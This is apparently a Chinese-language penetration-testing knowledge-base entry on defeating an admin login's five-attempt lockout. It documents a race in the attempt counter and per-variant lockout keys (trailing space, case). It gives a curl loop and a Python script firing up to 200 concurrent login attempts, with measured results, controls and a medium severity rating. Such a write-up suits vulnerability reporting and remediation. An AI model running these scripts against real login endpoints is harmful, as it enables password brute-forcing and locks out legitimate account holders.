# 后台登录「5 次/15 分钟」锁定：非原子计数 + 用户名变体键

## 适用面
自研后台 JSON 登录口，统一信封：
- 失败：HTTP 200，约 87B `{"code":401,"message":"用户名或密码错误","data":null}`
- 锁定：HTTP 200，约 103B `{"code":403,"message":"账号已锁定，请 15 分钟后再试","data":null}`

（字节数与文案按目标实测校准，不要照抄。）

## 前提
- 零凭据；无图形验证码（同族 `/admin/auth/captcha` 恒 82B `{"code":5000}`，功能未实现）。
- 必须直连：`curl --noproxy '*'` 或 `requests.Session().trust_env=False`。走平台 mitm 代理会改变出口与响应，直接得出假结论。
- **每一轮爆发都换全新用户名**；同一个键只会成功一次，第二轮必然全 403，且会把真实账号打锁。
- 对生产实例只做顺序基线（本方法验证时生产侧仅 7 发顺序请求），并发仅打内部/灰度实例。

## 步骤 1 · 顺序基线（先确立配额）
```bash
H='http://<HOST>'; J='Content-Type: application/json'
for i in 1 2 3 4 5 6; do
  curl -s --noproxy '*' -X POST "$H/admin/auth/login" -H "$J" \
    -d "{\"username\":\"zzbase01\",\"password\":\"x$i\"}" -w ' [%{size_download}B]\n'
done
```
期望：#1–#5 → `401`（87B）；#6 → `403`（103B）。
**若第 3 发就 403 或第 10 发仍 401，说明配额不是 5，本条模型不适用，先修正基线。**

## 步骤 2 · 并发竞态（核心判据）
```python
import sys, json
import requests
from collections import Counter
from concurrent.futures import ThreadPoolExecutor

H     = "http://<HOST>"
USER  = sys.argv[1]          # 每轮换一个全新用户名
N     = int(sys.argv[2]) if len(sys.argv) > 2 else 200

def one(i):
    s = requests.Session()
    s.trust_env = False                     # 关键：绕平台 mitm 代理
    r = s.post(H + "/admin/auth/login", timeout=15,
               json={"username": USER, "password": "zzx%d" % i})
    try:
        code = json.loads(r.text).get("code")
    except Exception:
        code = None
    return code, len(r.content)

with ThreadPoolExecutor(max_workers=N) as ex:
    res = list(ex.map(one, range(N)))

print(Counter(res))
print("401 =", sum(1 for c, _ in res if c == 401))
```
判据（顺序只给 5 次，并发给得更多）：
| N(并发) | 401 数 | 403 数 |
|---|---|---|
| 30 | 7 | 23 |
| 40 | 6 | 34 |
| 60 | 8 | 52 |
| 80 | 12 | 68 |
| 150 | 8 | 142 |
| 200 | **15** | 185 |

要点：401 与 403 在同一毫秒量级返回，耗时无时序可分性（401 组 med≈285ms / 403 组 med≈274ms）⇒ 「查锁 → 比对 → 计数」三步没有加锁，一批请求同时通过查锁阶段。401 计数随 N 增长但有上限（本族封顶 15），不要把「15」当成固定值。

## 步骤 3 · 两个对照（排除误判，缺一不可）
- **对照 A**：先把某键顺序打到 403，再并发 150 发 → `403:150 / 401:0`。证明已锁键不会因并发复活 ⇒ 不是「全局限速缺失」。
- **对照 B**：同一个键紧接着再爆发第二批 150 发 → `403:150`。证明竞态窗口是一次性的，收益不能持续放大。
- 若 A/B 出现 401 ⇒ 结论改为「锁存写丢失（计数根本不落地）」，严重度上调。

## 步骤 4 · 变体键（第二重放大，与并发独立）
```
base = zztr122465
① {"username":"zztr122465"}      → 401   （第 1 发，未锁定）
② {"username":"zztr122465 "}     → 401   （尾随一个空格，未继承 base 的锁定）
③ 该变体连打 6 次               → 403   （自己上锁）
④ {"username":"zztr122465"}      → 401   （base 仍可用）
```
大小写同理：`lower` 连打 6 次锁死后，`UPPER` 仍返回 401。
⇒ 锁定键 = 提交的**原始用户名字符串**（未做 trim / 小写化 / Unicode 归一）。每换一个形态多得一份 5 次（并发下 6~15 次）配额。

## 影响与定级
- 该端点唯一反自动化控制就是这个锁定（无验证码）。实测单键单窗口 15 次真实比对（3×），叠加变体键后同一 15 分钟窗口对同一账户可达数百次 → 暴力/凭据强度验证从「不可行」变为「慢速可行」。
- 定 medium 而非 high 的理由：① 未取得任何账号（130 次强相关口令全 401）；② 变体键是否命中 `admin` 真实凭据行仍无 oracle（`password=null/int/数组/缺字段/超长` 6 类探针对 admin 与随机用户响应同形，耗时 161ms vs 171ms 重叠）。若后续证实库为 `utf8mb4_general_ci` + PAD SPACE（`'ADMIN'` / `'admin '` 与 `'admin'` 等值），可升 high。

## 常见失败原因
1. 没加 `--noproxy '*'` / `trust_env=False` → 出口与响应被代理改写，401 计数异常或全 403。
2. 复用同一个已锁的键 → 全 403，误判「竞态不存在」。每轮必须新键。
3. 共享 Session/连接池 → 请求被串行化，穿不过查锁阶段。每线程/每请求独立 Session。
4. 并发太低（<30）或线程未同刻起跑 → 401 只有 5 个，看不出差异。
5. 把 401 计数波动当噪声：必须跑 N=200 与至少两档 N 复现，并用 A/B 对照收口。

## 证伪条件
- 同一键第二轮并发仍能取得 401（则「一次性窗口」不成立）；
- 并发 200 后的 401 只是把该键 5 次配额提前用完（随后顺序仍能再得 5 次）——则「豁免配额」不成立。
两条均已由对照 A/B 排除。

## 关联
- 同类「登录锁定/限速判据」写法：kb#28400（epay 后台登录锁定证据）、kb#28212（登录面无锁定面判据）。
- 同一目标的其它面：kb#28783（源站无 Host 校验取后台 SPA）、kb#28784（源站 33155 1Panel）、kb#28866（无 HSTS 被迫明文）。